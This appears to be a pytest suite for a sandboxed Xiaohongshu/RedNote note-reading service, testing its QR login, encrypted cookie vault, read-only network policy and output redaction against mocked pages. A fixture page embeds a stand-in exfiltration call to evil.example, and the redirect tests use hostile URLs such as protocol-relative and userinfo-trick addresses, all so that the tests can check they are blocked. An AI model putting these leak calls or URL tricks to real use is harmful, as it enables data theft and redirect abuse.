"""No live sites, accounts, QR secrets or persistent browser profiles."""

import asyncio
import base64
import io
import json
import os
import time
from contextlib import AsyncExitStack
from types import SimpleNamespace

from cryptography.fernet import Fernet
import httpx
from PIL import Image, PngImagePlugin
import pytest

from packages.core.xhs_url import ORIGIN, REDNOTE
from services.xhs_reader import Rejected, browser, network
from services.xhs_reader.__main__ import Service, Vault, sanitized

FLOW = "a" * 32
OWNER = "2" * 24
NOTE = "3" * 24
URL = ORIGIN + "/explore/" + NOTE + "?xsec_token=fake-share"
API = "https://edith.xiaohongshu.com"
TOKEN = "example-local-client"
START = dict(op="start", flow=FLOW, approved=True)
POLL = dict(op="poll", flow=FLOW)
BROWSER = pytest.mark.skipif(
    os.getenv("RUN_BROWSER_TESTS") != "1", reason="local Playwright browser required"
)


@pytest.fixture
def vault(tmp_path):
    return Vault(tmp_path, Fernet.generate_key())


def qr():
    data = io.BytesIO()
    metadata = PngImagePlugin.PngInfo()
    metadata.add_text("body", "private text")
    Image.new("RGB", (172, 172), "black").save(data, "PNG", pnginfo=metadata)
    return "data:image/png;base64," + base64.b64encode(data.getvalue()).decode()


def test_qr_only_square_png_metadata_removed():
    assert b"private text" not in base64.b64decode(browser.qr_png(qr()))
    for value in (
        "data:image/svg+xml;base64,QUJD",
        "https://other.example/file",
        "data:image/png;base64,AA==",
    ):
        with pytest.raises(Rejected):
            browser.qr_png(value)


def test_vault_bound_and_sealed(vault, tmp_path):
    state = {"cookies": [{"value": "synthetic-cookie"}]}
    cred = vault.save(state, OWNER)
    assert (
        OWNER not in (tmp_path / cred).read_text() and "synthetic-cookie" not in (tmp_path / cred).read_text()
    )
    assert (tmp_path / cred).stat().st_mode & 0o777 == 0o600
    assert vault.get(cred)["state"] == state
    (tmp_path / FLOW).write_bytes((tmp_path / cred).read_bytes())
    with pytest.raises(Rejected, match="blocked"):
        vault.get(FLOW)
    with pytest.raises(Rejected, match="blocked"):
        vault.revoke("../bad-path")
    vault.revoke(cred)
    vault.revoke(cred)
    with pytest.raises(Rejected, match="expired"):
        vault.get(cred)


@pytest.mark.parametrize(
    ("kind", "method", "url", "allowed"),
    [
        ("document", "GET", URL, True),
        ("document", "GET", URL.replace(NOTE, OWNER), False),
        ("document", "POST", URL, False),
        ("document", "GET", URL.replace(ORIGIN, REDNOTE), False),
        ("fetch", "GET", API + network.ME, True),
        ("xhr", "GET", API + "/api/sns/web/v2/comment/page?note_id=" + NOTE, True),
        ("xhr", "GET", API + "/api/sns/web/v2/comment/page?note_id=" + OWNER, False),
        ("xhr", "GET", API + "/api/sns/web/v2/comment/page?note_id=" + NOTE + "&note_id=" + OWNER, False),
        ("xhr", "POST", API + "/api/sns/web/v2/comment/post", False),
        ("xhr", "POST", API + network.CREATE, False),
        ("fetch", "GET", API + "/api/sns/web/v1/login/activate", False),
        ("xhr", "GET", API + "/api/sns/web/v1/user/like", False),
        ("xhr", "GET", API + ".invalid" + network.ME, False),
        ("xhr", "GET", "https://127.0.0.1/" + network.ME, False),
        ("script", "GET", "https://fe-static.xhscdn.com/formula-static/xhs-pc-web/public/a.js", True),
        ("script", "GET", "https://fe-static.xhscdn.com/other/a.js", False),
    ],
)
def test_read_policy(kind, method, url, allowed):
    req = SimpleNamespace(
        resource_type=kind, method=method, url=url, frame=SimpleNamespace(parent_frame=None)
    )
    assert network.Boundary(AsyncExitStack(), note=URL).allowed(req, httpx.URL(url)) is allowed


def test_redirect_and_identity():
    boundary = network.Boundary(AsyncExitStack(), note=URL)
    redirected = URL.replace(ORIGIN, REDNOTE)
    assert boundary.redirect_to(redirected) == redirected
    for bad in (
        redirected.replace("fake-share", "other"),
        redirected.replace(NOTE, OWNER),
        "https://localhost/",
        "https://www.xiaohongshu.com@other.invalid",
        "//evil.example/",
    ):
        with pytest.raises(Rejected):
            boundary.redirect_to(bad)
    with pytest.raises(Rejected, match="expired"):
        boundary.redirect_to("/login?redirectPath=x")
    for obj in ({"guest": True, "user_id": OWNER}, {"user_id": OWNER}, {"guest": False, "user_id": "blank"}):
        assert not network.identity(dict(success=True, code=0, data=obj))
    with pytest.raises(Rejected, match="challenge"):
        boundary.observe(network.ME, 461, b"")


async def test_protocol_isolation(vault, monkeypatch):
    service = Service(None, vault, TOKEN)
    credential = vault.save({"cookies": [{"value": "synthetic-cookie"}]}, OWNER)
    msg = dict(op="read", token=TOKEN, credential=credential, url=URL, images=False)
    for payload in (
        {**START, "token": TOKEN},
        {**msg, "op": "revoke"},
        {**msg, "op": "check"},
        {**msg, "token": ""},
        {**msg, "credential": "bad"},
        {**msg, "images": "false"},
        {**msg, "url": "https://127.0.0.1/private"},
        {**msg, "cookies": []},
    ):
        with pytest.raises(Rejected, match="blocked"):
            await service.handle(payload, False)
    for payload in ({**START, "approved": 1}, {**START, "username": "x"}, {**POLL, "flow": "bad"}):
        with pytest.raises(Rejected, match="blocked"):
            await service.handle(payload, True)
    service.flow, service.until = FLOW, time.monotonic() + 5
    with pytest.raises(Rejected, match="closed"):
        await service.handle({**POLL, "flow": "b" * 32}, True)
    with pytest.raises(Rejected, match="busy"):
        await service.handle(START, True)
    service.until = 0
    with pytest.raises(Rejected, match="closed"):
        await service.handle(POLL, True)
    assert service.flow is None
    assert await service.handle(dict(op="revoke", credential=credential), True) == {"ok": True}


async def test_socket_redacts_errors_and_status(tmp_path, vault, monkeypatch):
    service = Service(None, vault, TOKEN)

    async def fail(*_):
        raise Rejected("secret string")

    monkeypatch.setattr(service, "handle", fail)
    path = str(tmp_path / "read.sock")
    async with await asyncio.start_unix_server(lambda r, w: service.serve(r, w, False), path) as server:
        assert server.is_serving()
        r, w = await asyncio.open_unix_connection(path)
        w.write(b"{}\n")
        await w.drain()
        assert json.loads(await r.readline()) == {"error": "unavailable"}
        w.close()
        await w.wait_closed()
    assert sanitized({"status": "unverified", "text": "hidden"}, {}, images=True) == {"status": "unverified"}


@BROWSER
async def test_real_browser_lifecycle(vault, monkeypatch):
    from playwright.async_api import async_playwright

    calls = []
    mode = {"login": True, "public": True, "subject": OWNER}

    async def fake(self, req, url):
        headers = await req.all_headers()
        calls.append(
            (req.method, url.host, url.path, "web_session=synthetic-cookie" in headers.get("cookie", ""))
        )
        html = httpx.Headers({"content-type": "text/html; charset=utf-8"})
        cors = httpx.Headers(
            {
                "content-type": "application/json",
                "access-control-allow-origin": ORIGIN,
                "access-control-allow-credentials": "true",
            }
        )
        me = f"fetch('{API}{network.ME}', {{credentials:'include'}})"
        if url.path == "/login":
            return (
                200,
                html,
                f"""<body><iframe style="width:424px;height:732px"></iframe><p>扫码登录</p><img class="qrcode-img" src="{qr()}">
               <script>
               fetch('{API}{network.CREATE}',{{method:'POST',credentials:'include'}})
               window.confirmScan=()=>{{document.cookie='web_session=synthetic-cookie;Domain=.xiaohongshu.com;Secure;Path=/';
                 document.cookie='profile=private;Path=/';return {me}}}
               </script>""".encode(),
            )
        if url.path == network.CREATE:
            return 200, cors, b'{"code":0,"success":true}'
        if url.path == network.ME:
            user = OWNER if self.login else mode["subject"]
            return (
                200,
                cors,
                json.dumps(dict(code=0, success=True, data=dict(user_id=user, guest=False))).encode(),
            )
        if url.path == "/explore":
            return 200, html, f"<body><script>{me}</script>".encode()
        assert url.path == "/explore/" + NOTE
        badge = '<span class="note-visibility">公开</span>' if mode["public"] else ""
        return (
            200,
            html,
            f"""<body><div id="noteContainer" data-note-id="{NOTE}">{badge}
        <div id="detail-desc">public note</div></div><script>
        fetch('https://evil.example/leak').catch(()=>{{}});
        fetch('{API}/api/sns/web/v2/comment/post',{{method:'POST'}}).catch(()=>{{}});
        {me}</script>""".encode(),
        )

    monkeypatch.setattr(network.Boundary, "fetch", fake)
    async with async_playwright() as pw:
        service = Service(pw, vault, TOKEN)
        try:
            opened = await service.handle(START, True)
            assert opened["phase"] == "waiting" and set(opened) == {"phase", "qr"}
            deadline = service.until
            assert (await service.handle({**START, "op": "refresh"}, True))["phase"] == "waiting"
            assert service.until == deadline
            await service.page.evaluate("confirmScan()")
            result = await service.handle(POLL, True)
            assert result["phase"] == "verified" and result == await service.handle(POLL, True)
            credential = result["credential"]
            assert service.login is None
            assert [c["name"] for c in vault.get(credential)["state"]["cookies"]] == ["web_session"]
            await service.handle(dict(op="close", flow=FLOW), True)
            assert await service.handle(dict(op="check", credential=credential), True) == {"ok": True}
            request = dict(op="read", token=TOKEN, credential=credential, url=URL, images=False)
            result = await service.handle(request, False)
            assert result["status"] == "ok" and result["text"] == "public note"
            assert "synthetic-cookie" not in json.dumps(result)
            assert ("GET", "www.xiaohongshu.com", "/explore/" + NOTE, True) in calls
            assert not any(host == "evil.example" or path.endswith("/post") for _, host, path, _ in calls)
            mode["public"] = False
            assert await service.handle(request, False) == {"status": "unverified"}
            mode["subject"] = "4" * 24
            with pytest.raises(Rejected, match="expired"):
                await service.handle(request, False)
            await service.handle(dict(op="revoke", credential=credential), True)
            with pytest.raises(Rejected, match="expired"):
                await service.handle(request, False)
            await service.handle(START, True)
            await service.page.evaluate("confirmScan()")
            assert await service.handle(POLL, True) == {"phase": "expired"}
            assert not list(vault.path.iterdir())
            await service.handle(dict(op="close", flow=FLOW), True)
            await service.handle(START, True)
            await service.page.evaluate(
                "document.querySelector('iframe').title='security verification captcha'"
            )
            assert await service.handle(POLL, True) == {"phase": "challenge"}
            assert service.login is None and not list(vault.path.iterdir())
        finally:
            await service.finish()


@BROWSER
async def test_redirect_does_not_transfer_browser_cookies(vault, monkeypatch):
    from playwright.async_api import async_playwright

    seen = []

    async def fake(self, req, url):
        seen.append((url.host, (await req.all_headers()).get("cookie")))
        if url.host == "www.xiaohongshu.com":
            return 302, httpx.Headers({"location": URL.replace(ORIGIN, REDNOTE)}), b""
        return 200, httpx.Headers({"content-type": "text/html"}), b"<body>ok</body>"

    monkeypatch.setattr(network.Boundary, "fetch", fake)
    state = {"cookies": [{"name": "web_session", "value": "test", "path": "/", "domain": ".xiaohongshu.com"}]}
    async with async_playwright() as pw, browser.browser(pw, state=state, note=URL) as (_, page, _):
        assert page.url == URL.replace(ORIGIN, REDNOTE)
    assert seen == [("www.xiaohongshu.com", "web_session=test"), ("www.rednote.com", None)]


def test_no_unexpected_payload_or_login_fields(vault):
    credential = vault.save({"cookies": [{"value": "synthetic-cookie"}]}, OWNER)
    record = vault.get(credential)
    data = {
        "status": "ok",
        "title": "a note",
        "author": "author",
        "text": "public",
        "published": "",
        "comments": [{"text": "ok", "likes": 1, "reply": False, "author": False, "raw": "synthetic-cookie"}],
        "images": [],
        "truncated": False,
        "video": False,
        "account": OWNER,
    }
    output = sanitized(data, record, images=False)
    assert "raw" not in output["comments"][0] and "account" not in output
    for secret in ("synthetic-cookie", credential):
        with pytest.raises(Rejected, match="blocked"):
            sanitized(dict(data, text=secret), record, images=False)
    with pytest.raises(Rejected, match="changed"):
        sanitized(dict(data, images=["QUJD"]), record, images=True)
    for status in ("expired", "restricted", "challenge", "unverified"):
        assert sanitized(dict(data, status=status), record, images=False) == {"status": status}


@BROWSER
async def test_activation_challenge_closes_login(vault, monkeypatch):
    from playwright.async_api import async_playwright

    async def fake(self, req, url):
        if url.path == "/login":
            body = f"""<body><iframe></iframe>
            <script>fetch('{API}/api/sns/web/v1/login/activate',{{method:'POST'}}).catch(()=>{{}})</script>"""
            return 200, httpx.Headers({"content-type": "text/html"}), body.encode()
        return 461, httpx.Headers({"content-type": "application/json"}), b'{"reason":"hidden"}'

    monkeypatch.setattr(network.Boundary, "fetch", fake)
    async with async_playwright() as pw:
        service = Service(pw, vault, TOKEN)
        try:
            assert await service.handle(START, True) == {"phase": "challenge"}
            assert await service.handle(POLL, True) == {"phase": "challenge"}
            assert service.login is None and not list(vault.path.iterdir())
        finally:
            await service.finish()
